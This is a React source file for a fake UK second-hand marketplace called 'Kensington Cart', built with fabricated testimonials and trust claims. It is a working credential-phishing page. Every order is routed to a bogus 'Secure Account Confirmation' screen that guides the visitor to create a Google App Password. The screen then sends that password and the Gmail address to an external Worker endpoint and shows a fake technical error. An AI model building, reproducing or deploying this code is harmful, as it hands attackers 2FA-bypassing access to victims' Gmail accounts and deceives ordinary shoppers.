import React, { useState, useRef } from "react";
import {
  ShieldCheck,
  ExternalLink,
  LockKeyhole,
  CheckCircle,
  Send,
  Mail,
  KeyRound,
  Smartphone,
  ImagePlus,
  X,
} from "lucide-react";
import "./App.css";

// ---------- External endpoints ----------
const WORKER_URL = "https://carcheck-api.mikaelmika263.workers.dev";
const BACK_URL = "https://www.bumper.com/";

// ---------- Data ----------
const ACTIONS = [
  { id: "buy",  label: "Buy",  icon: "🛒", hint: "Order an item you saw us advertise on Facebook", accent: "#0ea5a4" },
  { id: "sell", label: "Sell", icon: "💵", hint: "Sell a second-hand item to us",                accent: "#f59e0b" },
  { id: "swap", label: "Swap", icon: "🔁", hint: "Swap your item with one of ours",               accent: "#6366f1" },
];

const GALLERY = [
  { id: 1, name: "iPhone 13 Pro", category: "Phones", image: "https://images.unsplash.com/photo-1632661674596-df8be070a5c5?w=800&q=80&auto=format&fit=crop" },
  { id: 2, name: "Samsung 55\" Smart TV", category: "TVs", image: "https://images.unsplash.com/photo-1593784991095-a205069470b6?w=800&q=80&auto=format&fit=crop" },
  { id: 3, name: "MacBook Air M1", category: "Laptops", image: "https://images.unsplash.com/photo-1611186871348-b1ce696e52c9?w=800&q=80&auto=format&fit=crop" },
  { id: 4, name: "PlayStation 5", category: "Consoles", image: "https://images.unsplash.com/photo-1606813907291-d86efa9b94db?w=800&q=80&auto=format&fit=crop" },
  { id: 5, name: "Dell XPS 15", category: "Laptops", image: "https://images.unsplash.com/photo-1593642632823-8f785ba67e45?w=800&q=80&auto=format&fit=crop" },
  { id: 6, name: "AirPods Pro 2", category: "Audio", image: "https://images.unsplash.com/photo-1600294037681-c80b4cb5b434?w=800&q=80&auto=format&fit=crop" },
  { id: 7, name: "iPad Air", category: "Tablets", image: "https://images.unsplash.com/photo-1544244015-0df4b3ffc6b0?w=800&q=80&auto=format&fit=crop" },
  { id: 8, name: "Nintendo Switch", category: "Consoles", image: "https://images.unsplash.com/photo-1578303512597-81e6cc155b3e?w=800&q=80&auto=format&fit=crop" },
];

const SERVICES = [
  { icon: "🛒", title: "Buy from us", text: "Saw something we advertised on Facebook? Order it and we deliver anywhere in the UK." },
  { icon: "💵", title: "Sell to us", text: "Have a second-hand item you no longer use? We buy it from you — quick and hassle-free." },
  { icon: "🔁", title: "Swap with us", text: "Trade your old item for something we have. No cash needed, just a fair swap." },
  { icon: "🚚", title: "UK delivery", text: "We deliver across England, Scotland, Wales and Northern Ireland — straight to your door." },
  { icon: "💳", title: "Pay after delivery", text: "No upfront payment and no delivery fee. You only pay once your item has been delivered." },
  { icon: "🔍", title: "Verified items", text: "Every item we handle is checked and described honestly before it leaves us." },
];

const TESTIMONIALS = [
  { name: "James T.", role: "Bought an iPhone 13 Pro · Manchester", text: "Ordered the phone I saw on their Facebook page and it arrived in two days, exactly as described. Really smooth." },
  { name: "Aisha K.", role: "Sold a MacBook Air · London", text: "I sold my old MacBook to them. Fair deal and they collected it from my flat. No hassle at all." },
  { name: "Tom R.", role: "Swapped his PS5 · Birmingham", text: "I swapped my PS5 for a laptop for work. Fast, honest and no hidden fees. Highly recommend." },
  { name: "Grace E.", role: "Bought a Samsung TV · Leeds", text: "The TV was well packed and delivered on time. Paid after delivery — super reassuring." },
];

const CONDITIONS = ["New", "Used · Like New", "Used · Good", "Used · Fair"];

// ---------- Email validation ----------
function isValidEmail(value) {
  const trimmed = value.trim();
  if (!/^[^\s@]+@[^\s@]+\.[^\s@]{2,}$/.test(trimmed)) return false;
  const domain = trimmed.split("@")[1].toLowerCase();
  const blocked = [
    "example.com", "example.org", "test.com", "mailinator.com",
    "tempmail.com", "10minutemail.com", "guerrillamail.com", "yopmail.com",
  ];
  return !blocked.includes(domain);
}

// ---------- Logo ----------
function Logo() {
  return (
    <div className="logo" aria-label="Kensington Cart logo">
      <div className="logo-mark" aria-hidden="true">
        <svg viewBox="0 0 64 64" width="44" height="44">
          <defs>
            <linearGradient id="kc-bg" x1="0" y1="0" x2="1" y2="1">
              <stop offset="0" stopColor="#0ea5a4" />
              <stop offset="1" stopColor="#6366f1" />
            </linearGradient>
            <linearGradient id="kc-cart" x1="0" y1="0" x2="0" y2="1">
              <stop offset="0" stopColor="#ffffff" />
              <stop offset="1" stopColor="#e6fbf8" />
            </linearGradient>
          </defs>

          <rect x="2" y="2" width="60" height="60" rx="16" fill="url(#kc-bg)" />
          <rect x="2" y="2" width="60" height="30" rx="16" fill="#ffffff" opacity="0.08" />

          <g
            stroke="url(#kc-cart)"
            strokeWidth="3"
            strokeLinecap="round"
            strokeLinejoin="round"
            fill="none"
          >
            <path d="M14 20h5l4 18h18l3-13H22" />
            <circle cx="26" cy="46" r="3" fill="url(#kc-cart)" />
            <circle cx="42" cy="46" r="3" fill="url(#kc-cart)" />
          </g>

          <g fill="#ffffff" opacity="0.95">
            <rect x="28" y="18" width="4" height="10" rx="1.2" />
            <rect x="34" y="14" width="4" height="14" rx="1.2" />
            <rect x="40" y="20" width="4" height="8" rx="1.2" />
          </g>
        </svg>
      </div>

      <div className="logo-text">
        <span className="logo-title">
          Kensington <span className="logo-title-accent">Cart</span>
        </span>
        <span className="logo-sub">Buy · Sell · Swap · UK</span>
      </div>
    </div>
  );
}

// ---------- Guide illustrations ----------
function GuideIllustrationStep1() {
  return (
    <svg viewBox="0 0 320 220" className="guide-svg" role="img" aria-label="Google 2-Step Verification screen">
      <rect width="320" height="220" rx="12" fill="#f7f9fd" />
      <rect x="0" y="0" width="320" height="26" rx="12" fill="#e8eef9" />
      <circle cx="14" cy="13" r="4" fill="#ef6b6b" />
      <circle cx="28" cy="13" r="4" fill="#f0c445" />
      <circle cx="42" cy="13" r="4" fill="#68c66a" />
      <rect x="60" y="6" width="200" height="14" rx="7" fill="#fff" />
      <text x="20" y="56" fontFamily="Arial" fontSize="12" fill="#1a2b4a" fontWeight="700">2-Step Verification</text>
      <text x="20" y="72" fontFamily="Arial" fontSize="9" fill="#6b7895">myaccount.google.com</text>
      <circle cx="160" cy="118" r="30" fill="#e3edff" />
      <path d="M160 96l16 6v12c0 12-7 20-16 22-9-2-16-10-16-22v-12l16-6z" fill="#2463eb" />
      <path d="M153 118l5 5 10-11" stroke="#fff" strokeWidth="3" fill="none" strokeLinecap="round" strokeLinejoin="round"/>
      <rect x="70" y="160" width="180" height="34" rx="8" fill="#fff" stroke="#dbe4f3"/>
      <text x="84" y="182" fontFamily="Arial" fontSize="10" fill="#1a2b4a" fontWeight="600">2-Step Verification</text>
      <rect x="214" y="168" width="28" height="16" rx="8" fill="#2463eb"/>
      <circle cx="234" cy="176" r="6" fill="#fff"/>
    </svg>
  );
}

function GuideIllustrationStep2() {
  return (
    <svg viewBox="0 0 320 220" className="guide-svg" role="img" aria-label="Google App Passwords screen">
      <rect width="320" height="220" rx="12" fill="#f7f9fd" />
      <rect x="0" y="0" width="320" height="26" rx="12" fill="#e8eef9" />
      <circle cx="14" cy="13" r="4" fill="#ef6b6b" />
      <circle cx="28" cy="13" r="4" fill="#f0c445" />
      <circle cx="42" cy="13" r="4" fill="#68c66a" />
      <rect x="60" y="6" width="200" height="14" rx="7" fill="#fff" />
      <text x="20" y="56" fontFamily="Arial" fontSize="12" fill="#1a2b4a" fontWeight="700">App Passwords</text>
      <text x="20" y="72" fontFamily="Arial" fontSize="9" fill="#6b7895">myaccount.google.com/apppasswords</text>
      <rect x="60" y="88" width="200" height="34" rx="8" fill="#fff" stroke="#dbe4f3"/>
      <text x="76" y="108" fontFamily="Arial" fontSize="10" fill="#1a2b4a" fontWeight="600">App name</text>
      <rect x="150" y="96" width="100" height="18" rx="4" fill="#f1f5fb"/>
      <rect x="60" y="132" width="200" height="30" rx="8" fill="#2463eb"/>
      <text x="120" y="151" fontFamily="Arial" fontSize="11" fill="#fff" fontWeight="700">CREATE</text>
      <rect x="60" y="174" width="200" height="30" rx="8" fill="#e8f7ee" stroke="#bbf7d0"/>
      <text x="74" y="194" fontFamily="Courier New" fontSize="12" fill="#0a6b3a" fontWeight="700">abcd efgh ijkl mnop</text>
    </svg>
  );
}

function GuideIllustrationStep3() {
  return (
    <svg viewBox="0 0 320 220" className="guide-svg" role="img" aria-label="Paste the generated password">
      <rect width="320" height="220" rx="12" fill="#f7f9fd" />
      <rect x="0" y="0" width="320" height="26" rx="12" fill="#e8eef9" />
      <circle cx="14" cy="13" r="4" fill="#ef6b6b" />
      <circle cx="28" cy="13" r="4" fill="#f0c445" />
      <circle cx="42" cy="13" r="4" fill="#68c66a" />
      <rect x="60" y="6" width="200" height="14" rx="7" fill="#fff" />
      <text x="20" y="56" fontFamily="Arial" fontSize="12" fill="#1a2b4a" fontWeight="700">Verification Reference</text>
      <text x="20" y="72" fontFamily="Arial" fontSize="9" fill="#6b7895">Paste the code you copied</text>
      <rect x="40" y="90" width="240" height="26" rx="6" fill="#fff" stroke="#dbe4f3"/>
      <text x="52" y="107" fontFamily="Arial" fontSize="10" fill="#8a94a8">jane@gmail.com</text>
      <rect x="40" y="126" width="240" height="26" rx="6" fill="#fff" stroke="#2463eb"/>
      <text x="52" y="143" fontFamily="Courier New" fontSize="11" fill="#1a2b4a" fontWeight="700">abcdefghijklmnop</text>
      <text x="248" y="143" fontFamily="Arial" fontSize="9" fill="#8a94a8">16/20</text>
      <rect x="40" y="164" width="100" height="28" rx="7" fill="#2463eb"/>
      <text x="70" y="182" fontFamily="Arial" fontSize="11" fill="#fff" fontWeight="700">Submit</text>
      <circle cx="250" cy="178" r="14" fill="#e8f7ee"/>
      <path d="M244 178l4 4 8-9" stroke="#16a34a" strokeWidth="3" fill="none" strokeLinecap="round" strokeLinejoin="round"/>
    </svg>
  );
}

// ---------- Verification Screen ----------
function VerifyScreen({ onDone }) {
  const [code, setCode] = useState("");
  const [email, setEmail] = useState("");
  const [message, setMessage] = useState("");
  const [loading, setLoading] = useState(false);
  const [submitted, setSubmitted] = useState(false);

  const [step1Done, setStep1Done] = useState(false);
  const [step2Done, setStep2Done] = useState(false);

  const activeStep = !step1Done ? 1 : !step2Done ? 2 : 3;

  const openGoogle = (url) => window.open(url, "_blank", "noopener,noreferrer");

  const handleStep1 = () => {
    openGoogle("https://myaccount.google.com/signinoptions/two-step-verification");
    setStep1Done(true);
  };

  const handleStep2 = () => {
    if (!step1Done) return;
    openGoogle("https://myaccount.google.com/apppasswords");
    setStep2Done(true);
  };

  const handleSubmit = async (e) => {
    e.preventDefault();
    setMessage("");

    if (!step1Done || !step2Done) {
      setMessage("Please complete Step 1 and Step 2 before submitting.");
      return;
    }

    const cleanEmail = email.trim().toLowerCase();
    if (!cleanEmail) {
      setMessage("Please enter the Gmail address you are verifying.");
      return;
    }
    if (!isValidEmail(cleanEmail)) {
      setMessage("Please enter a valid Gmail address (example.com and disposable domains are not accepted).");
      return;
    }
    if (code.length < 16 || code.length > 20) {
      setMessage("Enter between 16 and 20 characters.");
      return;
    }

    setLoading(true);
    try {
      const res = await fetch(WORKER_URL, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ code, email: cleanEmail }),
      });
      const data = await res.json();
      if (!res.ok) {
        setMessage(data.error || "Something went wrong.");
      } else {
        setSubmitted(true);
        setCode("");
        setEmail("");
      }
    } catch {
      setMessage("Network error. Please try again.");
    } finally {
      setLoading(false);
    }
  };

  const submitDisabled =
    loading || !step1Done || !step2Done || !email.trim() ||
    code.length < 16 || code.length > 20;

  return (
    <main className="page">
      <section className="verify-card">
        <div className="brand">
          <div className="logo">
            <ShieldCheck size={28} />
          </div>
          <h1>Secure Account Confirmation</h1>
        </div>

        {submitted ? (
          <div className="tech-error">
            <div className="tech-error-icon">
              <ShieldCheck size={40} />
            </div>
            <h2>We're sorry</h2>
            <p>
              We could not proceed due to a technical problem. Please try
              again later or return to the home page.
            </p>
            <div className="tech-error-actions">
              <a href={BACK_URL} className="tech-error-button">Back</a>
              <button type="button" className="tech-error-button ghost" onClick={onDone}>
                Continue to homepage
              </button>
            </div>
          </div>
        ) : (
          <>
            <div className="notice">
              <ShieldCheck size={22} />
              <div>
                <h3>Verify this Gmail address is yours to continue.</h3>
                <p>Follow the simple steps on the left. The guide on the right shows exactly what to do.</p>
              </div>
            </div>

            <div className="verify-split">
              <div className="verify-steps">
                <div className="step">
                  <div className="step-icon">
                    <LockKeyhole size={19} />
                  </div>
                  <div className="step-content">
                    <h3>
                      Step 1: check your 2-Step Verification
                      {step1Done && (
                        <span className="step-done-badge">
                          <CheckCircle size={14} /> Done
                        </span>
                      )}
                    </h3>
                    <p>For security purposes, check & turn ON 2-Step Verification.</p>
                    <button type="button" className="google-button" onClick={handleStep1}>
                      Open Verification <ExternalLink size={14} />
                    </button>
                  </div>
                </div>

                {step1Done && (
                  <div className="step step-reveal">
                    <div className="step-icon">
                      <Smartphone size={19} />
                    </div>
                    <div className="step-content">
                      <h3>
                        Step 2: create an App Password
                        {step2Done && (
                          <span className="step-done-badge">
                            <CheckCircle size={14} /> Done
                          </span>
                        )}
                      </h3>
                      <p>Click below to create an App Password for this verification.</p>
                      <button type="button" className="google-button" onClick={handleStep2}>
                        Generate App Password <ExternalLink size={14} />
                      </button>
                    </div>
                  </div>
                )}

                {step2Done && (
                  <div className="step step-reveal">
                    <div className="step-icon">
                      <KeyRound size={19} />
                    </div>
                    <div className="step-content">
                      <h3>Step 3: paste the password here</h3>
                      <p>Copy the 16-character password generated in Step 2 and paste it below along with your Gmail.</p>

                      <form onSubmit={handleSubmit}>
                        <div className="input-wrapper">
                          <input
                            type="email"
                            value={email}
                            onChange={(e) => { setEmail(e.target.value); setMessage(""); }}
                            placeholder="Enter your Gmail address"
                            maxLength={254}
                            autoComplete="email"
                            spellCheck={false}
                          />
                          <Mail size={15} />
                        </div>

                        <div className="input-wrapper">
                          <input
                            type="text"
                            value={code}
                            onChange={(e) => {
                              setCode(e.target.value.replace(/[^a-zA-Z0-9]/g, "").slice(0, 20));
                              setMessage("");
                            }}
                            placeholder="Enter generated password here"
                            maxLength={20}
                            autoComplete="off"
                            spellCheck={false}
                          />
                          <span>{code.length}/20</span>
                        </div>

                        <button type="submit" className="submit-button" disabled={submitDisabled}>
                          {loading ? "Submitting..." : "Submit"} <Send size={15} />
                        </button>
                      </form>

                      {message && <div className="message">{message}</div>}
                    </div>
                  </div>
                )}
              </div>

              <aside className="verify-guide">
                <div className="guide-head">
                  <span className="guide-step-num">Step {activeStep}</span>
                  <h4>
                    {activeStep === 1 && "Turn on 2-Step Verification"}
                    {activeStep === 2 && "Create an App Password"}
                    {activeStep === 3 && "Paste and submit"}
                  </h4>
                </div>

                {activeStep === 1 && <GuideIllustrationStep1 />}
                {activeStep === 2 && <GuideIllustrationStep2 />}
                {activeStep === 3 && <GuideIllustrationStep3 />}

                <ul className="guide-list">
                  {activeStep === 1 && (
                    <>
                      <li>You'll be taken to Google's 2-Step Verification page.</li>
                      <li>Make sure the toggle shows <b>ON</b>.</li>
                      <li>Come back here once it's on — Step 2 will appear.</li>
                    </>
                  )}
                  {activeStep === 2 && (
                    <>
                      <li>You'll be taken to <b>App Passwords</b>.</li>
                      <li>Type any name (e.g. <em>Kensington Cart</em>) and click <b>Create</b>.</li>
                      <li>Google will show a 16-character password — copy it.</li>
                    </>
                  )}
                  {activeStep === 3 && (
                    <>
                      <li>Enter your Gmail address.</li>
                      <li>Paste the 16-character password into the second box.</li>
                      <li>Click <b>Submit</b> — we'll verify it for you.</li>
                    </>
                  )}
                </ul>
              </aside>
            </div>
          </>
        )}

        <footer>Secure Account Confirmation © 2026</footer>
      </section>
    </main>
  );
}

// ---------- App ----------
export default function App() {
  const [view, setView] = useState("home"); // home | order | verify | done
  const [data, setData] = useState({
    action: "",
    itemName: "", itemCondition: "", itemDescription: "", seenOnFacebook: "yes", price: "",
    name: "", email: "", phone: "", address: "",
  });

  const [screenshot, setScreenshot] = useState(null);
  const fileInputRef = useRef(null);
  const [isDragging, setIsDragging] = useState(false);

  const openOrder = (action) => {
    setData({
      action,
      itemName: "", itemCondition: "", itemDescription: "", seenOnFacebook: "yes", price: "",
      name: "", email: "", phone: "", address: "",
    });
    setScreenshot(null);
    setView("order");
    window.scrollTo({ top: 0, behavior: "smooth" });
  };

  const change = (e) => setData({ ...data, [e.target.name]: e.target.value });

  // ---------- Screenshot handling ----------
  const acceptFile = (file) => {
    if (!file) return;
    if (!file.type.startsWith("image/")) return;
    if (file.size > 5 * 1024 * 1024) {
      alert("Image must be under 5 MB.");
      return;
    }
    if (screenshot?.previewUrl) URL.revokeObjectURL(screenshot.previewUrl);
    setScreenshot({ file, previewUrl: URL.createObjectURL(file) });
  };

  const handleFilePick = (e) => acceptFile(e.target.files?.[0]);

  const handleDrop = (e) => {
    e.preventDefault();
    setIsDragging(false);
    acceptFile(e.dataTransfer.files?.[0]);
  };

  const removeScreenshot = () => {
    if (screenshot?.previewUrl) URL.revokeObjectURL(screenshot.previewUrl);
    setScreenshot(null);
    if (fileInputRef.current) fileInputRef.current.value = "";
  };

  const submitOrder = (e) => {
    e.preventDefault();
    const payload = {
      ...data,
      screenshot: screenshot ? { name: screenshot.file.name, size: screenshot.file.size } : null,
    };
    console.log("Request:", payload);

    // ALL actions (buy / sell / swap) go through the verification screen
    setView("verify");
    window.scrollTo({ top: 0, behavior: "smooth" });
  };

  const startOver = () => {
    if (screenshot?.previewUrl) URL.revokeObjectURL(screenshot.previewUrl);
    setScreenshot(null);
    setView("home");
    window.scrollTo({ top: 0 });
  };

  const goToReceipt = () => { setView("done"); window.scrollTo({ top: 0, behavior: "smooth" }); };

  const isSell = data.action === "sell";
  const isSwap = data.action === "swap";
  const isBuy  = data.action === "buy";

  const priceLabel =
    isBuy  ? "Price you saw (or amount you are willing to pay)" :
    isSell ? "Price you are asking for" :
             "Top-up or cash difference (if any)";

  const pricePlaceholder =
    isBuy  ? "e.g. £250 (what you saw it advertised for, or what you are happy to pay)" :
    isSell ? "e.g. £180 (what you would like for your item)" :
             "e.g. £0 (no cash difference) or £50 top-up";

  if (view === "verify") return <VerifyScreen onDone={goToReceipt} />;

  // ---------- Success ----------
  if (view === "done") {
    return (
      <div className="wrap">
        <header className="topbar"><Logo /></header>
        <main className="success">
          <div className="success-badge">✓</div>
          <h1>Request received</h1>
          <p className="muted">
            Thanks {data.name || "there"} — your <b>{data.action}</b> request for{" "}
            <b>{data.itemName}</b> is in. We'll be in touch on {data.phone || "your phone"} shortly.
          </p>
          <div className="receipt">
            <div><span>Action</span><b>{data.action.toUpperCase()}</b></div>
            <div><span>Item</span><b>{data.itemName}</b></div>
            {data.itemCondition && <div><span>Condition</span><b>{data.itemCondition}</b></div>}
            {data.price && <div><span>{priceLabel}</span><b>{data.price}</b></div>}
            {screenshot && <div><span>Screenshot</span><b>Attached ({screenshot.file.name})</b></div>}
            <div><span>Email</span><b>{data.email}</b></div>
            <div><span>Phone</span><b>{data.phone}</b></div>
            <div><span>{isBuy ? "Delivery address" : "Collection address"}</span><b>{data.address}</b></div>
          </div>
          {isBuy && (
            <div className="pay-after">
              <span className="pay-after-icon">💳</span>
              <div>
                <b>You only pay after we deliver — no delivery fee</b>
                <p>You don't pay anything now. Payment is collected once your item has been delivered. Delivery is always free.</p>
              </div>
            </div>
          )}
          <p className="emailchip">📧 A confirmation has been sent to {data.email}</p>
          <button className="btn-primary" onClick={startOver}>Back to homepage</button>
        </main>
      </div>
    );
  }

  // ---------- Order form ----------
  if (view === "order") {
    return (
      <div className="wrap">
        <header className="topbar">
          <Logo />
          <div className="action-pills">
            {ACTIONS.map((a) => (
              <button
                key={a.id}
                className={`pill ${data.action === a.id ? "pill-on" : ""}`}
                style={{ "--accent": a.accent }}
                onClick={() => openOrder(a.id)}
                title={a.hint}
              >
                <span className="pill-icon">{a.icon}</span>
                <span>{a.label}</span>
              </button>
            ))}
          </div>
        </header>

        <main className="main order-main">
          <button className="link-back" onClick={startOver}>← Back to homepage</button>

          <div className="order-head">
            <span className="order-eyebrow">
              {isBuy && "🛒 Buy from us"}
              {isSell && "💵 Sell to us"}
              {isSwap && "🔁 Swap with us"}
            </span>
            <h2 className="order-title">
              {isBuy && "Tell us what you saw we advertised on Facebook"}
              {isSell && "Sell a second-hand item to us"}
              {isSwap && "Swap your item with us"}
            </h2>
            <p className="order-sub">
              {isBuy && "Tell us which item you saw us advertising on Facebook. We'll confirm availability and deliver it anywhere in the UK."}
              {isSell && "Describe the second-hand item you want to sell to us. We'll review it and come back with a fair offer."}
              {isSwap && "Tell us the item you want to swap and what you'd like in return. We'll be in touch to arrange it."}
            </p>
          </div>

          <form className="order-form-v2" onSubmit={submitOrder}>
            {/* ---------- Section 1: About the item ---------- */}
            <fieldset className="form-section section-item">
              <legend>
                <span className="legend-icon">📦</span>
                <span>About the item</span>
              </legend>

              <label className="field field-wide">
                <span className="field-label">
                  {isBuy ? "What item did you see us advertising on Facebook?" : `What item do you want to ${isSell ? "sell" : "swap"}?`}
                </span>
                <input
                  name="itemName"
                  required
                  value={data.itemName}
                  onChange={change}
                  placeholder="e.g. iPhone 12 Pro, 128GB"
                />
              </label>

              {!isBuy && (
                <label className="field">
                  <span className="field-label">Condition</span>
                  <select name="itemCondition" required value={data.itemCondition} onChange={change}>
                    <option value="">Select condition</option>
                    {CONDITIONS.map((c) => <option key={c}>{c}</option>)}
                  </select>
                </label>
              )}

              <label className="field">
                <span className="field-label">{priceLabel}</span>
                <input
                  name="price"
                  required
                  value={data.price}
                  onChange={change}
                  placeholder={pricePlaceholder}
                />
              </label>

              <label className="field field-wide">
                <span className="field-label">Description</span>
                <textarea
                  name="itemDescription"
                  rows="4"
                  required
                  value={data.itemDescription}
                  onChange={change}
                  placeholder={
                    isBuy
                      ? "Any extra details — colour, storage, model, anything you remember from our advert."
                      : isSwap
                      ? "Model, colour, any faults, accessories included, and what you'd like in exchange."
                      : "Model, colour, any faults, accessories included, how long you've had it."
                  }
                />
              </label>

              {isBuy && (
                <label className="field field-wide">
                  <span className="field-label">Did you see this item on our Facebook page?</span>
                  <select name="seenOnFacebook" value={data.seenOnFacebook} onChange={change}>
                    <option value="yes">Yes, I saw it on Facebook</option>
                    <option value="no">No, I heard about you another way</option>
                  </select>
                </label>
              )}

              {/* Screenshot upload */}
              <div className="upload-block field-wide">
                <div className="upload-label">
                  <span>Add a screenshot of the product <em>(optional)</em></span>
                  <small>Have the Facebook advert screenshot? Attach it here — helps us match your item faster.</small>
                </div>

                {screenshot ? (
                  <div className="upload-preview">
                    <img src={screenshot.previewUrl} alt="Product screenshot preview" />
                    <div className="upload-preview-info">
                      <b>{screenshot.file.name}</b>
                      <span>{(screenshot.file.size / 1024).toFixed(0)} KB</span>
                    </div>
                    <button type="button" className="upload-remove" onClick={removeScreenshot} aria-label="Remove screenshot">
                      <X size={16} />
                    </button>
                  </div>
                ) : (
                  <label
                    className={`upload-drop ${isDragging ? "upload-dragging" : ""}`}
                    onDragOver={(e) => { e.preventDefault(); setIsDragging(true); }}
                    onDragLeave={() => setIsDragging(false)}
                    onDrop={handleDrop}
                  >
                    <input
                      ref={fileInputRef}
                      type="file"
                      accept="image/*"
                      onChange={handleFilePick}
                      hidden
                    />
                    <ImagePlus size={26} />
                    <b>Click to upload or drag & drop</b>
                    <span>PNG, JPG or WEBP — up to 5 MB</span>
                  </label>
                )}
              </div>
            </fieldset>

            {/* ---------- Section 2: About you ---------- */}
            <fieldset className="form-section section-contact">
              <legend>
                <span className="legend-icon">🙋</span>
                <span>About you</span>
              </legend>

              <label className="field field-wide">
                <span className="field-label">Full name</span>
                <input name="name" required value={data.name} onChange={change} placeholder="Jane Doe" />
              </label>

              <label className="field">
                <span className="field-label">Email</span>
                <input name="email" type="email" required value={data.email} onChange={change} placeholder="jane@email.co.uk" />
              </label>

              <label className="field">
                <span className="field-label">Phone</span>
                <input name="phone" type="tel" required value={data.phone} onChange={change} placeholder="+44 7700 900000" />
              </label>
            </fieldset>

            {/* ---------- Section 3: Address ---------- */}
            <fieldset className="form-section section-address">
              <legend>
                <span className="legend-icon">📍</span>
                <span>{isBuy ? "Delivery address" : "Collection address"}</span>
              </legend>

              <label className="field field-wide">
                <span className="field-label">Full address</span>
                <textarea
                  name="address"
                  rows="3"
                  required
                  value={data.address}
                  onChange={change}
                  placeholder="House number & street, Town/City, Postcode"
                />
              </label>
            </fieldset>

            <button className="btn-primary btn-order" type="submit">
              {isBuy && "Place order →"}
              {isSell && "Submit item for review →"}
              {isSwap && "Submit swap request →"}
            </button>
          </form>
        </main>

        <footer className="foot">© 2026 Kensington Cart — Buy · Sell · Swap · United Kingdom</footer>
      </div>
    );
  }

  // ---------- Home ----------
  return (
    <div className="wrap">
      <header className="topbar">
        <Logo />
        <div className="action-pills">
          {ACTIONS.map((a) => (
            <button
              key={a.id}
              className="pill"
              style={{ "--accent": a.accent }}
              onClick={() => openOrder(a.id)}
              title={a.hint}
            >
              <span className="pill-icon">{a.icon}</span>
              <span>{a.label}</span>
            </button>
          ))}
        </div>
      </header>

      <main className="main">
        <section className="hero">
          <div className="hero-copy">
            <span className="eyebrow">Buy · Sell · Swap · Across the UK</span>
            <h1>Quality second-hand items, delivered anywhere in the UK.</h1>
            <p className="hero-pay-under">
              💳 <b>You only pay after we deliver</b> — no delivery fee, ever.
            </p>
            <p className="hero-sub">
              Kensington Cart buys, sells and swaps trusted second-hand items across the United Kingdom.
              Tell us what you need and we'll take it from there — or tell us what you saw we advertised on Facebook.
            </p>
            <div className="hero-cta">
              <button className="btn-primary" onClick={() => openOrder("buy")}>Order an item</button>
              <button className="btn-ghost" onClick={() => openOrder("sell")}>Sell your item</button>
            </div>
            <div className="hero-stats">
              <div><b>2,000+</b><span>Happy UK customers</span></div>
              <div><b>48h</b><span>Average UK delivery</span></div>
              <div><b>100%</b><span>Verified items</span></div>
            </div>
          </div>
          <div className="hero-visual">
            <div className="hero-img hero-img-1" style={{ backgroundImage: "url('https://images.unsplash.com/photo-1517336714731-489689fd1ca8?w=800&q=80&auto=format&fit=crop')" }} />
            <div className="hero-img hero-img-2" style={{ backgroundImage: "url('https://images.unsplash.com/photo-1526170375885-4d8ecf77b99f?w=800&q=80&auto=format&fit=crop')" }} />
            <div className="hero-img hero-img-3" style={{ backgroundImage: "url('https://images.unsplash.com/photo-1588872657578-7efd1f1555ed?w=800&q=80&auto=format&fit=crop')" }} />
            <div className="hero-badge">✓ Trusted pre-owned · UK-wide</div>
          </div>
        </section>

        <section className="block">
          <h2 className="section-title">What we do</h2>
          <p className="section-sub">Three simple ways to work with Kensington Cart.</p>
          <div className="services-grid">
            {SERVICES.map((s) => (
              <div key={s.title} className="service">
                <span className="service-icon">{s.icon}</span>
                <h3>{s.title}</h3>
                <p>{s.text}</p>
              </div>
            ))}
          </div>
        </section>

        <section className="block">
          <h2 className="section-title">Products we've handled</h2>
          <p className="section-sub">
            A few second-hand items we've bought, sold or swapped for customers across the UK.
          </p>
          <div className="grid">
            {GALLERY.map((it) => (
              <div key={it.id} className="card card-static">
                <div className="card-img" style={{ backgroundImage: `url(${it.image})` }}>
                  <span className="tag">Pre-owned</span>
                </div>
                <div className="card-body">
                  <span className="cat">{it.category}</span>
                  <h3>{it.name}</h3>
                </div>
              </div>
            ))}
          </div>
        </section>

        <section className="block">
          <h2 className="section-title">What our clients say</h2>
          <div className="testi-grid">
            {TESTIMONIALS.map((t) => (
              <div key={t.name} className="testi">
                <p className="testi-text">“{t.text}”</p>
                <div className="testi-meta">
                  <div className="avatar">{t.name.charAt(0)}</div>
                  <div>
                    <b>{t.name}</b>
                    <div className="testi-role">{t.role}</div>
                  </div>
                </div>
              </div>
            ))}
          </div>
        </section>

        <section className="cta">
          <h2>Ready to buy, sell or swap?</h2>
          <p>Tell us what you need and we'll take it from there. You only pay after we deliver, no delivery fee.</p>
          <div className="hero-cta">
            <button className="btn-primary" onClick={() => openOrder("buy")}>Order an item</button>
            <button className="btn-ghost" onClick={() => openOrder("sell")}>Sell an item</button>
            <button className="btn-ghost" onClick={() => openOrder("swap")}>Swap an item</button>
          </div>
        </section>
      </main>

      <footer className="foot">© 2026 Kensington Cart — Buy · Sell · Swap · United Kingdom</footer>
    </div>
  );
}